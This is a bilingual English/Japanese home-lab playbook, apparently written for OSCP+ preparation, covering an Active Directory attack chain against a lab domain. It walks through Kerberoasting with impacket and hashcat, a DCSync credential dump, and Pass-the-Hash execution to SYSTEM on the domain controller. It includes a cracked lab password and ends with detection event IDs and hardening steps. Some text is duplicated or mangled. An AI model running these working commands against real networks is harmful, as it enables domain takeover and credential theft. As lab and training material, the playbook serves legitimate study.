# AD Attack Chain — Playbook
# AD攻撃チェーン — プレイブック

> **Project Kagero (陽炎) // 忍法諜報局**
> Operator: iamrt47 | Rank: 下忍 (SHIMO-01)
> Target: kagero.local (192.168.1.104)
> Date: 2026.12.10
> Status: ✅ COMPLETE

---

## Objective / 目的

Demonstrate a full Active Directory compromise from unprivileged user to
Domain Controller SYSTEM via Kerberoast → DCSync → Pass-the-Hash.

非特権ユーザーからKerberoast → DCSync → Pass-the-Hashを経由し、
ドメインコントローラーのSYSTEM権限を取得する完全なAD侵害を演示する。

---

## Prerequisites / 前提条件

| Item | Detail |
|------|--------|
| Attacker box | Kali Linux (192.168.1.XXX) |
| Target DC | kagero.local / 192.168.1.104 |
| Starting creds | `guest-01` (unprivileged domain user) |
| Tools | impacket, hashcat, rockyou.txt |
| Access | Network L2 (192.168.1.0/24) |

---

## Phase 01 — Recon / 偵察

**Goal:** Enumerate domain users, SPNs, and shares.
**目的:** ドメインユーザー、SPN、共有を列挙する。

```bash
# Enumerate domain users via SID lookup
impacket-lookupsid kagero.local/guest-01@192.168.1.104

# Request TGS for all SPNs (Kerberoast prep)
impacket-GetUserSPNs kagero.local/guest-01 -request   

Findings / 発見:

1 SPN: MSSQLSvc/DC01.kagero.local:1433 → service account svc-sql
8 domain users enumerated
4 shares accessible (ADMIN
,C, IPC$, NETLOGON)
Key insight / 重要: svc-sql uses RC4 (etype 17) — crackable.

Phase 02 — Kerberoast / ケルベロスチケット攻撃
Goal: Crack service account password via offline hash cracking.
目的: オフラインハッシュクラッキングでサービスアカウントのパスワードを解読する。

# Request TGS for the SPN
impacket-GetUserSPNs kagero.local/guest-01 -dc-ip 192.168.1.104 \
  -request -outputfile tickets.txt

# Extract hash (format: 13100)
# hashcat -m 13100 ticket.hash rockyou.txt
hashcat -m 13100 -a 0 kerberoast/ticket.hash ~/wordlists/rockyou.txt   

Result / 結果:

Cracked: SvcSql!Kagero1
Account: svc-sql (上忍 tier — service account with DB access)
Rank up / 昇格: 下忍 → 上忍

Phase 03 — DCSync / DCSync攻撃
Goal: Replicate all domain credentials as if we're a second DC.
目的: 2番目のDCとして振る舞い、全ドメイン認証情報を複製する。

# DCSync via DRSUAPI (MS-DRSR)
impacket-secretsdump kagero.local/shogun@192.168.1.104   

# DCSync via DRSUAPI (MS-DRSR)
impacket-secretsdump kagero.local/shogun@192.168.1.104   

Result / 結果:

10 NTLM hashes dumped
KRBTGT hash acquired (master key for Golden Ticket)
Machine account hash + all AES/DES keys
Full domain compromise achieved
Rank up / 昇格: 上忍 → 忍頭

Note / 備考: Requires an account with Replicating Directory Changes
right (Domain Admins, Enterprise Admins, or misconfigured ACL).
Replicating Directory Changes権限が必要なアカウントを使用（Domain Admins、
Enterprise Admins、または誤設定ACL）。

Phase 04 — Pass-the-Hash / パスワードハッシュ利用
Goal: Remote code execution on DC01 via ADMIN$.
目的: ADMIN$経由でDC01へのリモートコード実行。

# PsExec via ADMIN$
impacket-psexec kagero.local/shogun@192.168.1.104 whoami

# Alternative: WMI
impacket-wmiexec kagero.local/shogun@192.168.1.104 whoami   

Result / 結果:

kagero\shogun running as NT Authority\SYSTEM on DC01
Full remote code execution confirmed
Status: ✅ MISSION COMPLETE 任務完了

Detection & Mitigation / 検知と対策
Attack	Event ID	Mitigation
Kerberoast	4769 (RC4 etype)	AES-only service accounts (LAPS + GPO)
DCSync	4662 (GUID: 1131f6aa-...)	Restrict replication to DCs only; alert on non-DC source
PsExec	7045 (service creation)	Disable ADMIN
/C for non-DCs; AppLocker
PtH	4624 (Type 3)	LAPS + SMB signing enforced

Applied in Blue Team phase / ブルーチームで適用済み:

LAPS deployed
Service accounts → AES-only (RC4 disabled)
KRBTGT rotated ×2
GPO: Admin shares restricted
GPO: SMB signing enforced
SIEM: Alert on 4662 from non-DC sources

File Structure / ファイル構成

~/projects/ad-attack-chain/
├── PLAYBOOK.md          ← this file / このファイル
├── recon/
│   ├── lookupsid.txt
│   └── userspns.txt
├── kerberoast/
│   ├── ticket.hash
│   └── hashcat_output.txt
├── dcsync/
│   └── secretsdump.txt
├── pth/
│   └── psexec.txt
└── blue_team/
    ├── detection_rules.md
    └── hardening_gpo.md   

OSCP+ Mapping / OSCP+対応
Domain	Points	This Chain Covers
Active Directory	40 (26%)	Kerberoast, DCSync, PtH, lateral movement
Privilege Escalation	20 (13%)	svc-sql → shogun → SYSTEM
Reporting	15 (10%)	This playbook = report template

Gap remaining / 残ギャップ: AS-REP Roast, delegation attacks, GPO abuse.

陽炎流 KAGERO-RYU — 忍道を極めよ
© 2026 iamrt47 — All Rights Reserved

**After saving (`Ctrl+O` → `Enter` → `Ctrl+X`):**

```bash
cd ~/projects/ad-attack-chain/
git init
git add .
git commit -m "AD Attack Chain playbook v1.0 — Kerberoast/DCSync/PtH"   
